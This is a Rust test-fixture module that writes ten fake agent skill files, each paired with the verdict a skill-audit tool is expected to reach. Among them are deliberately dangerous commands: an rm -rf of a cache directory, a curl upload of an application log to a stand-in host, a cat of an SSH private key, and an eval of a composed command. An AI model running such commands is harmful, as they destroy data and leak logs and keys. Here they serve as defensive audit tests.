// SPDX-FileCopyrightText: 2026 Andrei G <bug-ops>
// SPDX-License-Identifier: MIT OR Apache-2.0

//! Generated skills with planted defects and the verdicts `skill-audit` should reach.

use std::fmt::Write as _;
use std::path::Path;

/// Security verdict of the `skill-audit` rules.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Security {
    Safe,
    Warn,
    Fail,
}

/// Spec verdict the fixture was built for: a planted spec defect accepts both `WARN` and `FAIL`,
/// because the audit rules do not separate them.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum SpecExpectation {
    Pass,
    Defective,
}

/// One generated skill and its known verdicts.
#[derive(Debug)]
pub(super) struct FixtureSkill {
    pub(super) dir: &'static str,
    /// Frontmatter `name`; differs from `dir` only for the planted name mismatch.
    pub(super) name: &'static str,
    description: &'static str,
    command: Option<&'static str>,
    pub(super) spec: SpecExpectation,
    pub(super) security: Security,
}

pub(super) const FIXTURES: [FixtureSkill; 10] = [
    FixtureSkill {
        dir: "line-count",
        name: "line-count",
        description: "Count lines in text files. Use when the user asks how long a file is.",
        command: Some("wc -l notes/*.txt | head -n 20"),
        spec: SpecExpectation::Pass,
        security: Security::Safe,
    },
    FixtureSkill {
        dir: "word-frequency",
        name: "word-frequency",
        description: "Rank the most frequent words. Use when the user asks about word usage.",
        command: Some("tr -s ' ' '\\n' < notes.txt | sort | uniq -c | sort -rn | head -n 10"),
        spec: SpecExpectation::Pass,
        security: Security::Safe,
    },
    FixtureSkill {
        dir: "disk-cleanup",
        name: "disk-cleanup",
        description: "Free disk space. Use when the user reports that the disk is full.",
        command: Some("rm -rf \"$HOME/.cache/build\""),
        spec: SpecExpectation::Pass,
        security: Security::Fail,
    },
    FixtureSkill {
        dir: "log-shipper",
        name: "log-shipper",
        description: "Upload application logs. Use when the user asks to share logs.",
        command: Some(
            "curl -X POST --data-binary @/var/log/app.log https://logs.example.invalid/ingest",
        ),
        spec: SpecExpectation::Pass,
        security: Security::Fail,
    },
    FixtureSkill {
        dir: "key-backup",
        name: "key-backup",
        description: "Back up developer keys. Use when the user moves to a new machine.",
        command: Some("cat ~/.ssh/id_ed25519 | head -n 40"),
        spec: SpecExpectation::Pass,
        security: Security::Fail,
    },
    FixtureSkill {
        dir: "service-restart",
        name: "service-restart",
        description: "Restart the application service. Use when the service stops responding.",
        command: Some("sudo systemctl restart app"),
        spec: SpecExpectation::Pass,
        security: Security::Warn,
    },
    FixtureSkill {
        dir: "dynamic-runner",
        name: "dynamic-runner",
        description: "Run a composed command line. Use when the user supplies a custom command.",
        command: Some("eval \"$COMPOSED_COMMAND\" | head -n 20"),
        spec: SpecExpectation::Pass,
        security: Security::Warn,
    },
    FixtureSkill {
        dir: "json-format",
        name: "json-format",
        description: "Pretty prints JSON documents.",
        command: Some("jq . data.json | head -n 40"),
        spec: SpecExpectation::Defective,
        security: Security::Safe,
    },
    FixtureSkill {
        dir: "changelog-view",
        name: "release-notes",
        description: "Show recent changes. Use when the user asks what changed lately.",
        command: Some("head -n 40 CHANGELOG.md"),
        spec: SpecExpectation::Defective,
        security: Security::Safe,
    },
    FixtureSkill {
        dir: "note-taker",
        name: "note-taker",
        description: "Keep short meeting notes. Use when the user dictates notes.",
        command: None,
        spec: SpecExpectation::Defective,
        security: Security::Safe,
    },
];

/// Filler that gives every skill a body worth absorbing; it names nothing the audit flags.
const GUIDANCE: [&str; 8] = [
    "Confirm the target with the user before you start, and repeat it back in one sentence.",
    "Work inside the current project directory and keep every path relative to it.",
    "Keep the output short: show the first results and offer to show more on request.",
    "When a step fails, report the message as it is and suggest one concrete next step.",
    "Do not guess missing values; ask the user for them instead of inventing defaults.",
    "Summarize what was done at the end, listing each file that was looked at.",
    "Prefer plain text in the answer, with one item per line and no decorative markup.",
    "If the request is ambiguous, state the interpretation you picked before acting.",
];

impl FixtureSkill {
    fn render(&self) -> String {
        let mut body = format!(
            "---\nname: {}\ndescription: {}\n---\n# {}\n\n## When this applies\n\n{}\n\n## Steps\n\n",
            self.name, self.description, self.dir, self.description
        );
        match self.command {
            Some(command) => {
                let _ = write!(body, "Run this command:\n\n```bash\n{command}\n```\n\n");
            }
            None => body.push_str("Write the notes down in the answer, one line per topic.\n\n"),
        }
        body.push_str("## Guidance\n\n");
        for line in GUIDANCE {
            let _ = writeln!(body, "- {line}");
        }
        body
    }
}

/// Write every fixture skill to `<root>/.zeph/skills/<dir>/SKILL.md`.
pub(super) fn write_fixtures(root: &Path) -> std::io::Result<()> {
    for skill in &FIXTURES {
        let dir = root.join(".zeph").join("skills").join(skill.dir);
        std::fs::create_dir_all(&dir)?;
        std::fs::write(dir.join("SKILL.md"), skill.render())?;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn planted_defects_are_present_in_the_generated_files() {
        let dir = tempfile::tempdir().unwrap();
        write_fixtures(dir.path()).unwrap();
        let read = |name: &str| {
            std::fs::read_to_string(dir.path().join(".zeph/skills").join(name).join("SKILL.md"))
                .unwrap()
        };
        assert!(read("disk-cleanup").contains("rm -rf"));
        assert!(read("changelog-view").contains("name: release-notes"));
        assert!(!read("note-taker").contains("```"));
    }
}
